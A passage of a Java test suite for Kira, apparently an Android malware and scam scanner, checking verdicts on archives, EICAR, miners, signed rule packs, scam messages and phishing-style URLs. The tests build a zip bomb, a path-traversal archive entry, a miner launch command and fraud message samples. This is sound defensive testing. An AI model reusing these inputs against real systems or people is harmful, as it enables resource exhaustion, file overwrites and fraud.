                z.putNextEntry(new java.util.zip.ZipEntry((String) nameAndData[i]));
                Object d = nameAndData[i + 1];
                z.write(d instanceof String ? ((String) d).getBytes(StandardCharsets.UTF_8) : (byte[]) d);
                z.closeEntry();
            }
        }
        return b.toByteArray();
    }

    static byte[] fakeElf(String text) {
        byte[] t = text.getBytes(StandardCharsets.ISO_8859_1);
        byte[] out = new byte[64 + t.length];
        out[0] = 0x7f; out[1] = 'E'; out[2] = 'L'; out[3] = 'F';
        System.arraycopy(t, 0, out, 64, t.length);
        return out;
    }

    /** Adds the repository (without .git and build outputs) to a ZIP, like the "Kira_x.y.z_SOURCE.zip" archives. */
    static void addTree(java.util.zip.ZipOutputStream z, File root, File f) throws Exception {
        String rel = root.toPath().relativize(f.toPath()).toString().replace('\\', '/');
        if (rel.equals(".git") || rel.startsWith("build-output") || rel.endsWith("/build") || rel.startsWith(".gradle")) return;
        if (f.isDirectory()) { File[] l = f.listFiles(); if (l != null) { java.util.Arrays.sort(l); for (File x : l) addTree(z, root, x); } return; }
        z.putNextEntry(new java.util.zip.ZipEntry("Kira/" + rel));
        try (InputStream in = new java.io.FileInputStream(f)) { byte[] buf = new byte[65536]; int n; while ((n = in.read(buf)) > 0) z.write(buf, 0, n); }
        z.closeEntry();
    }

    static void archives(File assets, File root) throws Exception {
        ContentAnalyzer a = analyzer(assets);

        // 1) Kira's own source archive (rules, signature database, tests with EICAR, build scripts, gradle wrapper)
        if (new File(root, "app/src/main/assets/rules/kira_rules.txt").isFile()) {
            File src = File.createTempFile("kira-src", ".zip");
            try (java.util.zip.ZipOutputStream z = new java.util.zip.ZipOutputStream(new java.io.FileOutputStream(src))) {
                addTree(z, root, root);
                z.putNextEntry(new java.util.zip.ZipEntry("Kira/gradle/wrapper/gradle-wrapper.jar"));
                z.write(zip("org/gradle/wrapper/GradleWrapperMain.class", new byte[]{(byte) 0xCA, (byte) 0xFE, (byte) 0xBA, (byte) 0xBE, 0, 0, 0, 52}));
                z.closeEntry();
            }
            Verdict v = new Verdict(); v.target = "Kira_SOURCE.zip";
            try (InputStream in = new java.io.FileInputStream(src)) { a.scanZip(in, "Kira_SOURCE.zip", src.length(), 0, v, new ContentAnalyzer.ZipState(), false); }
            src.delete();
            check(!v.isThreat() && v.level != Verdict.Level.MALWARE, "arhiva cu sursele Kira NU mai e MALWARE 100/100 (primit: " + v.levelText() + " " + v.riskScore + " " + firstReasons(v) + ")");
            check(hasReason(v, "Proiect de cod sursă") || hasReason(v, "Instrumente de dezvoltare"), "scripturile de build și gradle-wrapper.jar sunt explicate, nu semnalate");
            check(hasReason(v, "referință") || hasReason(v, "text"), "regulile/semnăturile proprii sunt raportate ca referințe");
        }

        // 2) EICAR: the test file, the test file in a ZIP, and the string inside other files
        Verdict e1 = scanBytes(a, assets, "eicar.com.txt", (EICAR + "\r\n").getBytes(StandardCharsets.ISO_8859_1));
        check(e1.level == Verdict.Level.MALWARE && e1.confirmed && "Malware confirmat".equals(e1.levelText()), "EICAR cu rând nou: „Malware confirmat” (fișier de test)");
        Verdict e2 = scanBytes(a, assets, "eicar.zip", zip("eicar.com", EICAR));
        check(e2.level == Verdict.Level.MALWARE, "EICAR în ZIP detectat");
        Verdict e3 = scanBytes(a, assets, "kira_rules.txt", ("# reguli\nEICAR_TEST|malware|x|all=" + EICAR + "|any=\n").getBytes(StandardCharsets.ISO_8859_1));
        check(e3.level == Verdict.Level.CLEAN && hasReason(e3, "referință"), "șirul EICAR într-un fișier de reguli: curat, explicat ca referință");
        Verdict e4 = scanBytes(a, assets, "KiraTests.java", ("static final String E = \"" + EICAR + "\";").getBytes(StandardCharsets.ISO_8859_1));
        check(e4.level == Verdict.Level.CLEAN, "șirul EICAR în cod sursă: curat");
        Verdict e5 = scanBytes(a, assets, "eicar-bom.txt", ("\uFEFF" + EICAR).getBytes(StandardCharsets.UTF_8));
        check(e5.level == Verdict.Level.MALWARE, "EICAR salvat cu BOM (Notepad) detectat");

        // 3) XMRig: executable vs library vs source vs documentation vs signature list
        String miner = "xmrig 6.21 randomx stratum+tcp://pool.example:3333 donate-level";
        Verdict x1 = scanBytes(a, assets, "xmrig", fakeElf(miner));
        check(x1.level == Verdict.Level.SUSPICIOUS && x1.category != null && x1.category.contains("executabil"), "XMRig executabil: Suspect (program de minat) " + x1.category);
        Verdict x2 = scanBytes(a, assets, "libxmrig.so", fakeElf(miner));
        check(x2.level == Verdict.Level.SUSPICIOUS && x2.category != null && x2.category.contains("bibliotecă"), "XMRig bibliotecă .so: Suspect, descris ca bibliotecă");
        Verdict x3 = scanBytes(a, assets, "README.md", ("# Miner\nThis app uses xmrig with stratum+tcp:// pools and randomx.").getBytes(StandardCharsets.UTF_8));
        check(x3.level == Verdict.Level.CLEAN && hasReason(x3, "documentație care doar menționează"), "documentație despre XMRig: curat");
        Verdict x4 = scanBytes(a, assets, "Miner.java", ("String pool = \"stratum+tcp://x\"; // xmrig randomx").getBytes(StandardCharsets.UTF_8));
        check(x4.level == Verdict.Level.CLEAN && hasReason(x4, "Cod sursă"), "cod sursă care menționează XMRig: curat");
        Verdict x5 = scanBytes(a, assets, "signatures.db", ("SQLite format 3\0 ... xmrig minergate coinhive").getBytes(StandardCharsets.ISO_8859_1));
        check(x5.level == Verdict.Level.CLEAN, "bază de semnături care conține „xmrig”: curat");
        Verdict x6 = scanBytes(a, assets, "start.sh", ("#!/bin/sh\n./xmrig -o stratum+tcp://pool:3333 --randomx").getBytes(StandardCharsets.UTF_8));
        check(x6.level == Verdict.Level.INFO && !x6.isThreat(), "script care pornește un miner: „Atenție”, nu malware");

        // 4) never "Curat" when something was not checked
        byte[] good = zip("a.txt", "hello", "b.txt", "world");
        Verdict c1 = scanBytes(a, assets, "trunchiat.zip", java.util.Arrays.copyOf(good, 38));
        check(!"Curat".equals(c1.levelText()) && c1.status == Verdict.Status.CORRUPT, "arhivă trunchiată: nu e „Curat” (" + c1.levelText() + " " + c1.status + ")");
        byte[] enc = zip("secret.txt", "data");
        enc[6] |= 1;                                     // general purpose flag: entry is encrypted
        Verdict c2 = scanBytes(a, assets, "parola.zip", enc);
        check("Analiză parțială".equals(c2.levelText()) && hasReason(c2, "parolă"), "arhivă cu parolă: „Analiză parțială” (" + c2.levelText() + ")");
        byte[] sz = new byte[64]; sz[0] = '7'; sz[1] = 'z'; sz[2] = (byte) 0xBC; sz[3] = (byte) 0xAF; sz[4] = 0x27; sz[5] = 0x1C;
        Verdict c3 = scanBytes(a, assets, "arhiva.7z", sz);
        check(!"Curat".equals(c3.levelText()) && hasReason(c3, "arhiva.7z"), "arhivă 7z stricată: nu e „Curat” (" + c3.levelText() + " " + c3.reasons + ")");
        Verdict c4 = scanBytes(a, assets, "imbricat.zip", zip("l1.zip", zip("l2.zip", zip("l3.zip", zip("l4.zip", zip("x.txt", "deep"))))));
        check(c4.limited || c4.status == Verdict.Status.PARTIAL, "arhive imbricate peste 3 niveluri: raportat parțial");

        // 5) zip bomb: stops at the limit, flags it, does not run out of memory
        java.io.ByteArrayOutputStream bb = new java.io.ByteArrayOutputStream();
        try (java.util.zip.ZipOutputStream z = new java.util.zip.ZipOutputStream(bb)) {
            z.setLevel(9);
            z.putNextEntry(new java.util.zip.ZipEntry("zeros.bin"));
            byte[] zero = new byte[1 << 20];
            for (int i = 0; i < 110; i++) z.write(zero);
            z.closeEntry();
        }
        Verdict bomb = scanBytes(a, assets, "bomba.zip", bb.toByteArray());
        check(bomb.isThreat() && hasReason(bomb, "bombă ZIP") && bomb.limited, "bombă ZIP (110 MB din " + (bb.size() / 1024) + " KB): oprită și semnalată");

        // 6) scripts: inside a source project they are normal, in a random archive they are mentioned
        Verdict p1 = scanBytes(a, assets, "proiect.zip", zip("p/build.gradle", "apply plugin", "p/build.sh", "#!/bin/sh\necho build"));
        check(p1.level == Verdict.Level.CLEAN && hasReason(p1, "Proiect de cod sursă"), "proiect de cod cu script de build: curat, explicat");
        Verdict p2 = scanBytes(a, assets, "poze.zip", zip("poza.jpg", "x", "run.sh", "#!/bin/sh\necho hi"));
        check(p2.level == Verdict.Level.INFO, "arhivă oarecare cu un script: „Atenție” (de verificat)");
        Verdict p3 = scanBytes(a, assets, "app.zip", zip("factura.pdf.apk", "x"));
        check(p3.isThreat(), "extensie dublă în arhivă (factura.pdf.apk): Suspect");

        // 7) Office documents with macros
        Verdict d1 = scanBytes(a, assets, "raport.docx", zip("word/document.xml", "<w:document/>", "word/vbaProject.bin", "x"));
        check(d1.level == Verdict.Level.INFO && hasReason(d1, "macro"), "document .docx cu macro-uri: „Atenție”");

        // 8) file kinds
        check(ContentAnalyzer.kind("x.so", fakeElf("a"), 64) == ContentAnalyzer.Kind.LIBRARY && ContentAnalyzer.kind("x", fakeElf("a"), 64) == ContentAnalyzer.Kind.EXECUTABLE
            && ContentAnalyzer.kind("BUILD.md", new byte[4], 4) == ContentAnalyzer.Kind.DOCUMENT && ContentAnalyzer.kind("kira.db", "SQLite format 3\0".getBytes(StandardCharsets.ISO_8859_1), 16) == ContentAnalyzer.Kind.DATA,
            "tipuri de fișiere: executabil / bibliotecă / documentație / bază de date");
    }

    // ------------------------------------------------------------------ Knowledge Packs: signature, tampering, downgrade, rollback

    static byte[] sign(java.security.PrivateKey k, byte[] data) throws Exception {
        java.security.Signature s = java.security.Signature.getInstance("SHA256withECDSA");
        s.initSign(k); s.update(data); return s.sign();
    }

    /** Builds a .kpack the way tools/kpack/kpack.py does. */
    static byte[] readAllStream(InputStream in) throws java.io.IOException {
        java.io.ByteArrayOutputStream b = new java.io.ByteArrayOutputStream(); byte[] buf = new byte[8192]; int n;
        while ((n = in.read(buf)) > 0) b.write(buf, 0, n);
        return b.toByteArray();
    }

    static int packMinApp = 1;

    static File pack(java.security.KeyPair kp, String version, java.util.Map<String, String> files, boolean includeKey, String tamperPath) throws Exception {
        StringBuilder m = new StringBuilder("format=kira-pack-1\nid=test-pack\nversion=" + version + "\ncreated=2026-12-17\nmin_app=" + packMinApp + "\ndescription=test\n");
        for (java.util.Map.Entry<String, String> f : files.entrySet()) {
            byte[] d = f.getValue().getBytes(StandardCharsets.UTF_8);
            m.append("file=").append(Hashing.sha256(d)).append(' ').append(d.length).append(' ').append(f.getKey()).append('\n');
        }
        byte[] manifest = m.toString().getBytes(StandardCharsets.UTF_8);
        File out = File.createTempFile("test", ".kpack");
        try (java.util.zip.ZipOutputStream z = new java.util.zip.ZipOutputStream(new java.io.FileOutputStream(out))) {
            z.putNextEntry(new java.util.zip.ZipEntry("manifest.txt")); z.write(manifest); z.closeEntry();
            z.putNextEntry(new java.util.zip.ZipEntry("manifest.sig")); z.write(sign(kp.getPrivate(), manifest)); z.closeEntry();
            if (includeKey) {
                z.putNextEntry(new java.util.zip.ZipEntry("key.pem"));
                z.write(("-----BEGIN PUBLIC KEY-----\n" + java.util.Base64.getEncoder().encodeToString(kp.getPublic().getEncoded()) + "\n-----END PUBLIC KEY-----\n").getBytes(StandardCharsets.US_ASCII));
                z.closeEntry();
            }
            for (java.util.Map.Entry<String, String> f : files.entrySet()) {
                z.putNextEntry(new java.util.zip.ZipEntry(f.getKey()));
                String d = f.getValue();
                if (f.getKey().equals(tamperPath)) d = d + " ";      // changed after signing
                z.write(d.getBytes(StandardCharsets.UTF_8)); z.closeEntry();
            }
        }
        return out;
    }

    static void knowledgePacks(File assets) throws Exception {
        java.security.KeyPairGenerator g = java.security.KeyPairGenerator.getInstance("EC");
        g.initialize(256);
        java.security.KeyPair publisher = g.generateKeyPair(), stranger = g.generateKeyPair();
        List<byte[]> trusted = new ArrayList<byte[]>();
        trusted.add(publisher.getPublic().getEncoded());
        try (InputStream in = new java.io.FileInputStream(new File(assets, "rules/message_rules.txt"))) {
            java.io.ByteArrayOutputStream b = new java.io.ByteArrayOutputStream(); byte[] buf = new byte[8192]; int n;
            while ((n = in.read(buf)) > 0) b.write(buf, 0, n);
            KnowledgePack.baseMessageRules = b.toByteArray();
        }

        java.util.Map<String, String> files = new java.util.LinkedHashMap<String, String>();
        files.put("rules/message_rules.txt", "version = p1\n@PACK_WORD = \\bfrobnicate\\b\nPACK_RULE | banca | 70 | strong | all=@PACK_WORD,@FEE | test\n");
        files.put("rules/yara/extra.yar", "rule Pack_Test { strings: $a = \"kira-pack-test\" condition: $a }");
        files.put("lists/hashes.txt", "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f | EICAR\n");
        files.put("lists/domains.txt", "evil-pack.example | threat\n");
        files.put("lists/allow_hashes.txt", "0000000000000000000000000000000000000000000000000000000000000000\n");
        files.put("rules/disabled_rules.txt", "MINER_STRATUM\n");

        File root = new File(System.getProperty("java.io.tmpdir"), "kira-packs-" + System.nanoTime());
        File staging = new File(root, "staging");

        File good = pack(publisher, "2026.12.17", files, true, null);
        KnowledgePack p = KnowledgePack.verifyAndExtract(good, staging, trusted, 240);
        check(p.version.equals("2026.12.17") && new File(staging, "rules/yara/extra.yar").isFile() && p.keyFingerprint != null, "pachet semnat corect: verificat și extras");
        KnowledgePack.promote(root);
        check(KnowledgePack.installed(new File(root, "active")).version.equals("2026.12.17"), "pachet activ după instalare");

        boolean refused;
        refused = false;
        try { KnowledgePack.verifyAndExtract(pack(publisher, "2026.12.18", files, true, "lists/domains.txt"), staging, trusted, 240); }
        catch (KnowledgePack.PackException e) { refused = e.getMessage().contains("modificat"); }
        check(refused && !staging.exists(), "pachet modificat după semnare: refuzat, nimic instalat");

        refused = false; boolean offerTrust = false;
        try { KnowledgePack.verifyAndExtract(pack(stranger, "2026.12.18", files, true, null), staging, trusted, 240); }
        catch (KnowledgePack.PackException e) { refused = true; offerTrust = e.untrustedKey && e.key != null; }
        check(refused && offerTrust, "pachet semnat cu o cheie necunoscută: refuzat, se arată amprenta cheii");

        refused = false;
        try { KnowledgePack.verifyAndExtract(pack(stranger, "2026.12.18", files, false, null), staging, trusted, 240); }
        catch (KnowledgePack.PackException e) { refused = !e.untrustedKey; }
        check(refused, "pachet fără semnătură validă: refuzat");

        java.util.Map<String, String> bad = new java.util.LinkedHashMap<String, String>(files);
        bad.put("rules/yara/bad.yar", "rule Bad { strings: $a = /regex/ condition: $a }");
        refused = false;
        try { KnowledgePack.verifyAndExtract(pack(publisher, "2026.12.18", bad, true, null), staging, trusted, 240); }
        catch (KnowledgePack.PackException e) { refused = e.getMessage().contains("bad.yar"); }
        check(refused, "pachet cu o regulă YARA greșită: refuzat înainte de instalare");

        java.util.Map<String, String> evil = new java.util.LinkedHashMap<String, String>();
        evil.put("../../shared_prefs/kira_prefs.xml", "x");
        refused = false;
        try { KnowledgePack.verifyAndExtract(pack(publisher, "2026.12.18", evil, true, null), staging, trusted, 240); }
        catch (KnowledgePack.PackException e) { refused = true; }
        check(refused, "pachet care încearcă să scrie în afara folderului: refuzat");

        refused = false;
        packMinApp = 999; File future = pack(publisher, "2026.12.19", files, true, null); packMinApp = 1;
        try { KnowledgePack.verifyAndExtract(future, staging, trusted, 240); } catch (KnowledgePack.PackException e) { refused = e.getMessage().contains("mai nouă"); }
        check(refused, "pachet care cere o versiune Kira mai nouă: refuzat");

        // a pack made by tools/kpack/kpack.py (openssl signature) is accepted by the app
        File kpy = new File(assets, "../../../../tools/kpack/kpack.py").getCanonicalFile();
        File work = new File(System.getProperty("java.io.tmpdir"), "kira-kpack-" + System.nanoTime());
        new File(work, "src/lists").mkdirs();
        java.nio.file.Files.write(new File(work, "src/lists/domains.txt").toPath(), "kpack-tool.example | threat\n".getBytes(StandardCharsets.UTF_8));
        boolean tool = false;
        try {
            if (new ProcessBuilder("openssl", "genpkey", "-algorithm", "EC", "-pkeyopt", "ec_paramgen_curve:P-256", "-out", "k.pem")
                    .directory(work).redirectErrorStream(true).start().waitFor() == 0
                && new ProcessBuilder("python3", kpy.getPath(), "build", "src", "--version", "1.0", "--id", "tool-test", "--key", "k.pem", "--out", "t.kpack")
                    .directory(work).redirectErrorStream(true).start().waitFor() == 0) tool = true;
        } catch (Exception e) { /* no python3/openssl here */ }
        if (tool) {
            String pem = new String(java.nio.file.Files.readAllBytes(new File(work, "k.pem").toPath()), StandardCharsets.US_ASCII);
            Process pub = new ProcessBuilder("openssl", "pkey", "-in", "k.pem", "-pubout").directory(work).start();
            byte[] pubPem = readAllStream(pub.getInputStream()); pub.waitFor();
            List<byte[]> toolKeys = new ArrayList<byte[]>();
            toolKeys.add(KnowledgePack.pemToDer(new String(pubPem, StandardCharsets.US_ASCII)));
            File st2 = new File(work, "staging");
            KnowledgePack tp = KnowledgePack.verifyAndExtract(new File(work, "t.kpack"), st2, toolKeys, 240);
            check(tp.id.equals("tool-test") && new File(st2, "lists/domains.txt").isFile() && pem.length() > 0, "pachet creat cu tools/kpack/kpack.py: acceptat de aplicație");
        } else System.out.println("  --  (sărit: python3/openssl lipsesc) pachet creat cu kpack.py");
        KnowledgePack.deleteTree(work);

        // new version + rollback
        java.util.Map<String, String> v2 = new java.util.LinkedHashMap<String, String>(files);
        v2.put("lists/domains.txt", "evil-pack.example | threat\nsecond.example | scam\n");
        KnowledgePack.verifyAndExtract(pack(publisher, "2026.12.20", v2, true, null), staging, trusted, 240);
        KnowledgePack.promote(root);
        check(KnowledgePack.installed(new File(root, "active")).version.equals("2026.12.20")
            && KnowledgePack.installed(new File(root, "previous")).version.equals("2026.12.17"), "versiune nouă activă, cea veche păstrată ca backup");
        check(KnowledgePack.rollback(root) && KnowledgePack.installed(new File(root, "active")).version.equals("2026.12.17"), "rollback: revine la versiunea anterioară");
        check(!KnowledgePack.rollback(root), "fără backup: rollback-ul nu strică nimic");
        check(KnowledgePack.compareVersions("2026.12.9", "2026.12.17") < 0 && KnowledgePack.compareVersions("1.10", "1.9") > 0, "versiunile se compară numeric");

        // the pack's rules really change what Kira detects
        MessageEngine withPack;
        try (InputStream base = new java.io.FileInputStream(new File(assets, "rules/message_rules.txt"));
             InputStream extra = new java.io.FileInputStream(new File(root, "active/rules/message_rules.txt"))) { withPack = new MessageEngine(base, extra); }
        check(withPack.errors.isEmpty() && withPack.analyze("Pentru frobnicate trebuie să achitați o taxă de 50 lei.", 0).level == Verdict.Level.SUSPICIOUS,
            "regula din pachet folosește tiparele incluse (@FEE) și detectează");
        KnowledgePack.deleteTree(root);
        good.delete();
    }

    static String firstReasons(Verdict v) { return v.reasons.size() > 3 ? v.reasons.subList(0, 3).toString() : v.reasons.toString(); }

    /** Gives its bytes, then throws (like a pipe closed with an error by the app that offers the file). */
    static final class FailingStream extends InputStream {
        private final byte[] data; private int pos; private final boolean failAtEnd, failOnClose;
        FailingStream(byte[] d, boolean failAtEnd, boolean failOnClose) { data = d; this.failAtEnd = failAtEnd; this.failOnClose = failOnClose; }
        @Override public int read() throws IOException { byte[] b = new byte[1]; int n = read(b, 0, 1); return n < 0 ? -1 : b[0] & 255; }
        @Override public int read(byte[] b, int off, int len) throws IOException {
            if (pos >= data.length) { if (failAtEnd) throw new IOException("Remote error: provider closed with error"); return -1; }
            int n = Math.min(len, data.length - pos);
            System.arraycopy(data, pos, b, off, n); pos += n; return n;
        }
        @Override public void close() throws IOException { if (failOnClose) throw new IOException("Remote error"); }
    }

    // ------------------------------------------------------------------ helpers

    static boolean hasRule(ContentRules.Matcher m, String id) { for (ContentRules.Rule r : m.matches()) if (id.equals(r.id)) return true; return false; }

    static void threat(String url, String what) {
        Verdict v = la.analyze(url, false);
        check(v.isThreat(), what + " → " + url + " (primit: " + v.levelText() + " " + v.riskScore + ")");
    }

    static void notThreat(String url, String what) {
        Verdict v = la.analyze(url, false);
        check(!v.isThreat() && v.riskScore < 20, what + " nu e semnalat → " + url + " (primit: " + v.levelText() + " " + v.riskScore + " " + v.reasons + ")");
    }

    static void scam(String text, int links, int minScore, String what) {
        Verdict v = la.analyzeMessage(text, links);
        check(v != null && v.level == Verdict.Level.SUSPICIOUS && v.riskScore >= minScore,
            "țeapă detectată: " + what + " (primit: " + (v == null ? "nimic" : v.levelText() + " " + v.riskScore + " " + v.reasons) + ")");
    }

    static void notScam(String text, int links, String what) { notScam(text, links, what, false); }

    /** allowAttention: an "Atenție" (never "Suspect") is acceptable for messages that do carry one real sign. */
    static void notScam(String text, int links, String what, boolean allowAttention) {
        Verdict v = la.analyzeMessage(text, links);
        check(v == null || (v.level != Verdict.Level.SUSPICIOUS && v.riskScore < (allowAttention ? 40 : 20)),
            "fără alarmă falsă: " + what + " (primit: " + (v == null ? "nimic" : v.levelText() + " " + v.riskScore + " " + v.reasons) + ")");
    }

    static boolean hasReason(Verdict v, String part) { for (String r : v.reasons) if (r.contains(part)) return true; return false; }

    // ------------------------------------------------------------------ USB Guard: root-name tricks

    // ------------------------------------------------------------------ 2.5.0: offline text model (AI)

    static void textModel(File assets, File root) throws Exception {
        TextModel m;
        try (InputStream in = new BufferedInputStream(new FileInputStream(new File(assets, "ml/kira_text.bin")))) { m = new TextModel(in); }
        check(m.attention > 0.3f && m.suspect >= m.attention && m.suspect < 1f, "model AI: praguri valide (" + m.attention + " / " + m.suspect + ")");
        // the phone must prepare text exactly like the training script (tools/ml/kiraml.py)
        int n = 0, tokBad = 0, featBad = 0, langBad = 0, probBad = 0;
        String firstBad = null;
        try (BufferedReader r = new BufferedReader(new InputStreamReader(new FileInputStream(new File(root, "tools/tests/ml_vectors.tsv")), StandardCharsets.UTF_8))) {
            String line;
            while ((line = r.readLine()) != null) {
                if (line.startsWith("#")) continue;
                String[] p = line.split("\t", -1);
                String text = p[0].replace("\\n", "\n").replace("\\\\", "\\");
                List<String> toks = TextModel.normalize(text, 3000);
                int[] f = TextModel.features(toks, 22);
                long sum = 0; for (int x : f) sum += x;
                n++;
                if (!String.join(" ", toks).equals(p[1])) { tokBad++; if (firstBad == null) firstBad = p[0] + " → java: " + String.join(" ", toks) + " / python: " + p[1]; }
                else if (f.length != Integer.parseInt(p[2]) || sum != Long.parseLong(p[3])) featBad++;
                if (!TextModel.language(toks).equals(p[4])) langBad++;
                TextModel.Result res = m.score(text);
                if (res.used && Math.abs(res.probability - Float.parseFloat(p[5])) > 0.01f) probBad++;
            }
        }
        check(n >= 300, "model AI: vectori de test (" + n + ")");
        check(tokBad == 0, "model AI: Java pregătește textul identic cu Python (" + tokBad + " diferențe; " + firstBad + ")");
        check(featBad == 0 && langBad == 0, "model AI: aceleași trăsături și limbă (" + featBad + " / " + langBad + " diferențe)");
        check(probBad == 0, "model AI: aceeași probabilitate ca la antrenare (" + probBad + " diferențe)");
        long t0 = System.nanoTime();
        for (int i = 0; i < 200; i++) m.score("Dear friend, the Buffett Foundation donated $4,750,500 to you, reply to confirm your email " + i);
        double ms = (System.nanoTime() - t0) / 1e6 / 200;
        check(ms < 20, "model AI: rapid (" + String.format("%.2f", ms) + " ms/mesaj)");
        TextModel.Result ru = m.score("Привет, как дела? Давно не виделись, напиши мне когда сможешь");
        check(!ru.used, "model AI: nu judecă limbi pe care nu le știe (rusă)");
        check(m.score("Congratulations! You have been selected to receive $2,500,000 from the Gates Foundation. Reply with your full name and address to claim.").probability >= m.suspect,
            "model AI: recunoaște o donație falsă în engleză");
        check(m.score("Salut, ne vedem mâine la 10 la cafeneaua din centru? Aduc și cărțile pe care ți le-am promis.").probability < m.attention,
            "model AI: mesaj personal normal sub prag");
    }

    /** 2.5.0: the cases Kyoto found on the phone with 2.4.0, and their look-alikes. */
    static void cases250() {
        // issue 4: English advance-fee "donation" e-mail (was Curat 0/100)
        scam("Dear Friend, I am pleased to inform you that the Buffett Foundation has donated the sum of $4,750,500.00 USD to you as part of our charity project. "
            + "Kindly reply to this email to confirm your email address so we can proceed.", 0, 70, "2.5.0: e-mail Buffett „donație” (era Curat 0)");
        scam("Fundația Buffett v-a donat suma de 4.750.500 USD. Vă rugăm să răspundeți la acest e-mail pentru confirmare.", 0, 70, "2.5.0: donație falsă, română");
        scam("Congratulations! Your email address has won £850,000 in the UK National Lottery. Contact our claims agent with your name and phone number.", 0, 50, "2.5.0: loterie falsă, engleză");
        scam("I am a lawyer to a late client who left $8.5 million with no next of kin. I want to present you as the beneficiary. Reply urgently.", 0, 50, "2.5.0: moștenire falsă, engleză");
        scam("Hey! Sorry, I accidentally sent my WhatsApp verification code to your number. Can you forward it to me?", 0, 70, "2.5.0: cod WhatsApp „din greșeală”, engleză");
        scam("Hello, my boss needs 5 Apple gift cards of $100 each for clients. Can you buy them and send me pictures of the codes?", 0, 60, "2.5.0: carduri cadou, engleză");
        scam("This is your bank's fraud team. Someone is trying to take money from your account. Transfer your savings to a safe account now.", 0, 70, "2.5.0: cont sigur, engleză");
        scam("Royal Mail: your parcel is on hold due to an unpaid customs fee of £1.99. Pay now: https://royalmail-redelivery.top/pay", 1, 40, "2.5.0: colet fals, engleză");
        notScam("Thanks for donating to the Red Cross! Your receipt for $25 is attached. You can manage your donations in your account.", 0, "2.5.0: chitanță de donație reală", true);
        notScam("Your one-time code to sign in to Revolut is 391-026. Revolut will never call you asking for this code.", 0, "2.5.0: OTP real, engleză");
        notScam("Your bank will never move your money to a safe account. Report suspicious calls to 159.", 0, "2.5.0: avertisment al băncii, engleză", true);
        notScam("Bună mamă! îmi trimiți și mie codul de la wifi? nu-l mai știu.", 0, "2.5.0: codul de la wifi nu e cod de cont");
        notScam("DPD: Coletul din afara UE are taxa logistică de 25 lei, plătită curierului la livrare. Detalii: https://www.dpd.com/ro", 1, "2.5.0: taxă reală plătită la curier", true);
        notScam("Mulțumim pentru donație! Asociația Salvați Copiii vă trimite chitanța pentru suma de 50 lei.", 0, "2.5.0: mulțumire pentru donație");
        notScam("BCR: Ați primit 1.750 lei în contul *6729. Info: https://www.bcr.ro/app", 1, "2.5.0: notificare bancară cu link oficial", true);
        notScam("ING: Ai primit 500,00 RON de la ION POPESCU în contul RO49INGB0000999900001234. Sold disponibil: 2.340,15 RON.", 0, "2.5.0: ING cu IBAN");

        // issue 3: a message with no clear signs is never called "Curat"
        Verdict ok = la.analyzeMessage("Salut! Ajung pe la 7 diseară, iau eu pâine. Ne vedem la cină.", 0);
        check(ok.level == Verdict.Level.CLEAN && "Nu am găsit semne clare".equals(ok.levelText()) && !hasReason(ok, "Curat"),
            "2.5.0: mesaj fără semne → „Nu am găsit semne clare”, nu „Curat” (primit: " + ok.levelText() + ")");
        check(hasReason(ok, "Modelul AI offline"), "2.5.0: arată și rezultatul modelului AI");

        // issue 5: casino spam on Google Cloud Storage with a hidden, encoded destination
        String b64 = java.util.Base64.getEncoder().encodeToString("https://casino-bonus.top/win?id=123".getBytes(StandardCharsets.UTF_8));
        Verdict c1 = la.analyze("http://storage.googleapis.com/kqzpmxvbt/tqwhrzlp.html#/?c=" + b64 + "&s=eyJ1IjoiMTIzIn0=", false);
        check(c1.level == Verdict.Level.SUSPICIOUS && c1.riskScore >= 40, "2.5.0: cazino pe storage.googleapis.com → Suspect (primit: " + c1.levelText() + " " + c1.riskScore + ")");
        check("casino-bonus.top".equals(c1.redirectTo), "2.5.0: destinația ascunsă după # este decodată (primit: " + c1.redirectTo + ")");
        check(!hasReason(c1, "nu este oficial") && hasReason(c1, "într-adevăr a Google"), "2.5.0: nu mai spune că googleapis.com nu e Google " + c1.reasons);
        check(hasReason(c1, "înșiruire de litere"), "2.5.0: explică numele aleatoriu");
        Verdict c2 = la.analyze("https://storage.googleapis.com/jonsnow/sun.html#/redirect.html?od=1sa621_8k5vzz7ul&lid=x9", false);
        check(c2.level == Verdict.Level.SUSPICIOUS, "2.5.0: redirect ascuns după # pe Google Cloud → Suspect (primit: " + c2.levelText() + " " + c2.riskScore + " " + c2.reasons + ")");
        String twice = java.util.Base64.getEncoder().encodeToString(java.util.Base64.getEncoder().encode("https://win-casino.top/?ref=9".getBytes(StandardCharsets.UTF_8)));
        Verdict c3 = la.analyze("https://storage.googleapis.com/xk29fjq/index.html#/?d=" + twice, false);
        check("win-casino.top".equals(c3.redirectTo), "2.5.0: decodează și base64 dublu (primit: " + c3.redirectTo + ")");
        threat("https://mybucket.s3.amazonaws.com/xqzvbnmt/index.html#/redirect?go=aHR0cHM6Ly9ldmlsLmV4YW1wbGUv", "2.5.0: același truc pe Amazon S3");
        threat("https://firebasestorage.googleapis.com/v0/b/app.appspot.com/o/login.html", "2.5.0: pagină de login pe Firebase Storage");
        notThreat("https://fonts.googleapis.com/css2?family=Roboto", "2.5.0: fonts.googleapis.com (Google, oficial)");
        notThreat("https://storage.googleapis.com/my-company-docs/report-2026.pdf", "2.5.0: un PDF pe Google Cloud");
        notThreat("https://raw.githubusercontent.com/BIV9925/Kira/main/README.md", "2.5.0: fișier pe GitHub");
        notThreat("https://www.amazon.de/gp/your-account/order-history", "2.5.0: amazon.de");
    }

    static void usbGuard() {
        java.util.List<String> d = java.util.Arrays.asList("Poze", "Documente", "System Volume Information");
        check(UsbHeuristics.rootCheck(d, java.util.Arrays.asList("lista.docx", "film.mp4")) == null, "stick normal: nimic suspect");
        Verdict v = UsbHeuristics.rootCheck(java.util.Arrays.asList(".Poze", "Documente"), java.util.Arrays.asList("Poze.lnk", "Documente.exe"));
        check(v != null && v.level == Verdict.Level.SUSPICIOUS && v.reasons.size() >= 2, "vierme USB: scurtătură/program cu numele folderului ascuns -> suspect");
        v = UsbHeuristics.rootCheck(java.util.Arrays.asList("\u00a0"), java.util.Arrays.asList("a.lnk", "b.lnk", "c.lnk"));
        check(v != null && v.level == Verdict.Level.SUSPICIOUS, "folder cu nume invizibil + doar scurtături -> suspect");
        v = UsbHeuristics.rootCheck(d, java.util.Arrays.asList("autorun.inf"));
        check(v != null && v.level == Verdict.Level.INFO, "autorun.inf singur: doar de urmărit, nu amenințare");
        v = UsbHeuristics.rootCheck(d, java.util.Arrays.asList("Poze.jpg"));
        check(v == null, "fișier normal cu același nume ca un folder (Poze.jpg): nu e suspect");

